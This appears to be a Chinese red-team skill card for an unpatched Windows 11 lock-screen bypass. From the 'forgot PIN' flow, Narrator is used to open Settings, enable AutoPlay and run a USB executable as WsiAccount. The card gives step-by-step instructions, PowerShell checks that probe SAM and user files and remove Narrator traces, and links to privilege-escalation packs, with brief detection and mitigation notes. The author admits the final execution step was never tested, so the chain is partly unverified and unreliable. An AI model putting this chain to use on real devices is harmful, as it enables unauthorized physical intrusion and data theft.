---
name: windows-narrator-lockscreen-bypass
aliases: ["锁屏讲读器能点出cmd", "win11锁屏怎么绕过去", "有物理接触但进不去系统", "讲述人设置里能开命令行吗"]
description: "Use when 有物理接触的 Windows 11 锁屏：Narrator 设置窗口逃逸到 WsiAccount 执行代码，绕过 BitLocker 前置。"
version: 1.0.0
revision_date: 2026-11-24
license: MIT
category: redteam
tags: [windows, lockscreen, narrator, bitlocker, physical, fastunlock, wsiaccount, 0day, privilege-escalation, 物理接触]
---

# FastUnlock — Narrator 锁屏逃逸（Windows 11 26H2，2026-11 未修 0day）

作者实测：Windows 11 **26H2 2026-11 补丁**、全盘 BitLocker 的机器，5 分钟内拿到 `WsiAccount` 上下文代码执行。前置：**物理接触** + 机器上至少一个账号绑了微软在线账号。

## 一、原理

微软重做 Narrator UI 时没拦住"锁屏用户上下文"里启动设置窗口（老代码只挡 SYSTEM）。点"我忘记 PIN"进入微软账号恢复流后，`Win+U` 开 Narrator，它会聚焦到一个**后台不可见**的 Narrator 自有窗口；从那个窗口能导航进设置 → 再借 AutoPlay/资源管理器落地执行。

## 二、步骤（原文流程）

1. 锁屏点「我忘记我的 PIN」（或其它触发微软账号重置的入口），等微软账号窗口出现。
2. `Win+U` → 点 Narrator（开启后立即聚焦后台那个窗口）。
3. 按住 **Caps Lock 不放** + 方向键导航；`Caps+Enter` 等于点击。
4. 目标是 **Math reading settings**（数学朗读设置）→ 进入设置窗口。
5. 设置窗口里：`Bluetooth & Devices` → `AutoPlay` → `Removable Drive` → 勾 `Open folder to view files (File Explorer)`。
6. 插 USB，Narrator 把焦点送到 explorer 挂载的 U 盘；同样 `Caps+方向键/Enter/Space` 导航，运行 U 盘里的 exe → 代码在 **WsiAccount** 上下文执行。

## 三.5 判据验证（落地后用 PowerShell 自证）

```powershell
# ── L3 硬判据：explorer.exe 的 owner 必须是 WsiAccount ──
Get-CimInstance Win32_Process -Filter "Name='explorer.exe'" | ForEach-Object {
  $o = $_.GetOwner(); "{0}\{1}  pid={2}" -f $o.Domain, $o.User, $_.ProcessId
}
#   期望 WSI\WsiAccount（或 NT AUTHORITY\* 的降权上下文）；SYSTEM/当前登录用户 = 没绕成

# ── 进程创建审计（需 Secpol 开 4688 + 命令行记录）──
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4688} -MaxEvents 30 -ErrorAction SilentlyContinue |
  Where-Object { $_.Message -match 'WsiAccount' } |
  Select-Object TimeCreated, @{n='Cmd';e={($_.Message -split "`n")[0]}} | Format-List

# ── 当前会话 / 身份 ──
query user
whoami /all
whoami /groups | Select-String 'Mandatory Label'

# ── BitLocker 是否仍锁（前置边界确认）──
manage-bde -status C: | Select-String 'Conversion Status|Protection Status|Percentage Encrypted'

# ── Narrator 是否真在跑 + 路径 ──
Get-Process Narrator -ErrorAction SilentlyContinue | Select-Object Id, Path, StartTime

# ── U 盘挂载点（AutoPlay 触发前提）──
Get-Volume | Where-Object DriveType -eq 'Removable' | Select-Object DriveLetter, FileSystemLabel, Size

# ── 落地后第一件事：测可达面（WsiAccount 通常非管理员）──
Get-ChildItem C:\Windows\System32\config\SAM -ErrorAction SilentlyContinue
Get-ChildItem "$env:USERPROFILE\Desktop" -ErrorAction SilentlyContinue | Select-Object -First 5 Name
#   能读用户目录但不能读 SAM ⇒ 边界正确；两个都能读 ⇒ 已是管理员上下文

# ── 退出清理（不留 Narrator/explorer 痕迹）──
Stop-Process -Name Narrator -Force -ErrorAction SilentlyContinue
```

## 三、判据与边界

- **L1**：`Win+U` 在锁屏可用；Narrator 启动后焦点落在不可见窗口（截图看不到但 Caps+方向键有朗读反馈）。
- **L2**：能进 Math reading settings（设置窗口出现）。
- **L3**：explorer 在 WsiAccount 下启动，U 盘程序被执行（任务管理器/事件日志可见 `explorer.exe` owner = WsiAccount）。
- 作者未测 Windows 10；不同 build 的 Narrator UI 路径可能变（设置项名字会改）。
- **最后一步未实机演示**：原文承认手上没有 U 盘，"U 盘程序以 WsiAccount 执行"是按经验判断；实测时先看 explorer owner 再跑载荷。
- 绕过的是"锁屏 → 用户桌面"这道门，不是 BitLocker 的离线加密本身；但物理接触 + 已解密运行态下等于全盘可取。

## 四、实战用途

- 红队物理入口（拿设备后的第一跳）；配合 `windows-kernel-rce-pack-2026` 做本地提权到 SYSTEM。
- 取证/应急：检查锁屏状态下的 Narrator/设置/explorer 进程树与 AutoPlay 注册表改动。
- 防守：不需要 Narrator 的终端用组策略/AppLocker 禁 `Narrator.exe`；锁屏禁用 `Win+U`（`NoWinKeys`）；BitLocker 加 **预启动 PIN**（本链在恢复流里操作，预启动 PIN 拦得住重启后的离线面）；关 AutoPlay（`NoDriveTypeAutoRun`）；USB 端口管控。

## 五、检测

- 安全日志 4688：`Narrator.exe` 在锁屏会话创建、其子进程 `explorer.exe`/`cmd.exe`、owner 为 `WsiAccount`。
- 注册表 `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\AutoplayHandlers` 异常变更。
- 物理面：锁屏期间出现 USB 挂载（partmgr/disk 事件）。

## 六、坑

- 必须有一个**在线微软账号**绑在机器上，否则"忘记 PIN"流不出现。
- Caps Lock 导航是 Narrator 的"扫描模式"，按错会退出扫描；慢按。
- 设置窗口里有的项要点两次（先聚焦再激活）。
- 26H2 之后补丁可能改 UI 名称，按"设置 → 设备 → 自动播放"语义找，不背英文。

## 七、相关卡

`windows-kernel-rce-pack-2026`（本地提权）、`lpe-miss-pack-2026`（Windows/Linux 提权合集）、`cve-2026-88235-trustfall-windows-cbs-lpe`（Windows LPE 另一条）。
